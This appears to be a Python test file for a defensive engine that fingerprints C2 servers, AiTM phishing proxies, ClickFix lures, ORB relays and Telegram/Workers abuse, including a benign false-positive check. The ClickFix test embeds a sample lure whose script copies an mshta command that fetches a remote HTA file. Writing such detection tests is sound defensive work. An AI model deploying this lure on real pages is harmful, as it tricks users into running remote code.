"""Tests for CF-014 C2, Stealer, AiTM, ClickFix, ORB & LOTS Infrastructure Fingerprinting Engine."""

from __future__ import annotations

from kermion.mcp_server import KermionMCPServer
from kermion.pivots import InfraFingerprintEngine, InfraObservation
from kermion.storage import DualGraphStore


def test_infra_fingerprinter_identifies_c2_aitm_clickfix_orb_lots_and_avoids_benign_fp() -> None:
    eng = InfraFingerprintEngine()

    # 1. Cobalt Strike TeamServer
    cs = eng.evaluate(
        InfraObservation(
            target="45.133.1.10",
            ports=[443, 50050],
            jarm="07d14d16d21d21d07c42d41d00041d24a458a375eef0c576d23a7bab9a9fb1",
        )
    )
    assert cs and cs[0].profile_id == "c2_cobalt_strike" and cs[0].confidence_score >= 90

    # 2. Evilginx AiTM phishing proxy
    aitm = eng.evaluate(
        InfraObservation(
            target="sso-login.example",
            http_headers="HTTP/1.1 200 OK\nSet-Cookie: ESTSAUTH=abc; Path=/\n",
            http_title="Sign in to your account",
            urls=["https://sso-login.example/common/oauth2/v2.0/authorize"],
        )
    )
    assert aitm and aitm[0].profile_id == "aitm_evilginx"

    # 3. ClickFix fake CAPTCHA clipboard lure
    cf = eng.evaluate(
        InfraObservation(
            target="verify-human.example",
            html_snippet="<div>Verify you are human: Press Win+R and Ctrl+V</div><script>navigator.clipboard.writeText('mshta https://45.133.1.11/v.hta')</script>",
        )
    )
    assert cf and cf[0].profile_id == "lure_clickfix_captcha"

    # 4. SOHO ORB relay
    orb = eng.evaluate(
        InfraObservation(
            target="118.174.128.34",
            ports=[22, 8291],
            ssh_banner="SSH-2.0-dropbear_2019.78",
            org="TOT Public Company Limited",
        )
    )
    assert orb and orb[0].profile_id == "infra_orb_relay"

    # 5. LOTS Telegram/Workers abuse
    lots = eng.evaluate(
        InfraObservation(
            target="drop.workers.dev",
            urls=["https://api.telegram.org/bot123456:AAFakeTokenXYZ/sendDocument"],
        )
    )
    assert lots and lots[0].profile_id == "infra_lots_abuse"

    # 6. Benign nginx server on port 443 MUST produce 0 false positives
    benign = eng.evaluate(
        InfraObservation(
            target="www.example.org",
            ports=[80, 443],
            http_title="Example Corporate Blog",
            http_headers="Server: nginx\nContent-Type: text/html",
        )
    )
    assert benign == []


def test_mcp_fingerprint_infrastructure_tool() -> None:
    store = DualGraphStore(":memory:")
    try:
        srv = KermionMCPServer(store=store)
        resp = srv.handle_request(
            {
                "jsonrpc": "2.0",
                "id": 21,
                "method": "tools/call",
                "params": {
                    "name": "fingerprint_infrastructure",
                    "arguments": {
                        "target": "45.133.1.55",
                        "ports": [40056],
                        "tls_subject": "CN=Havoc",
                    },
                },
            }
        )
        sc = resp["result"]["structuredContent"]
        assert sc["match_count"] >= 1
        assert sc["matches"][0]["profile_id"] == "c2_havoc"
    finally:
        store.close()
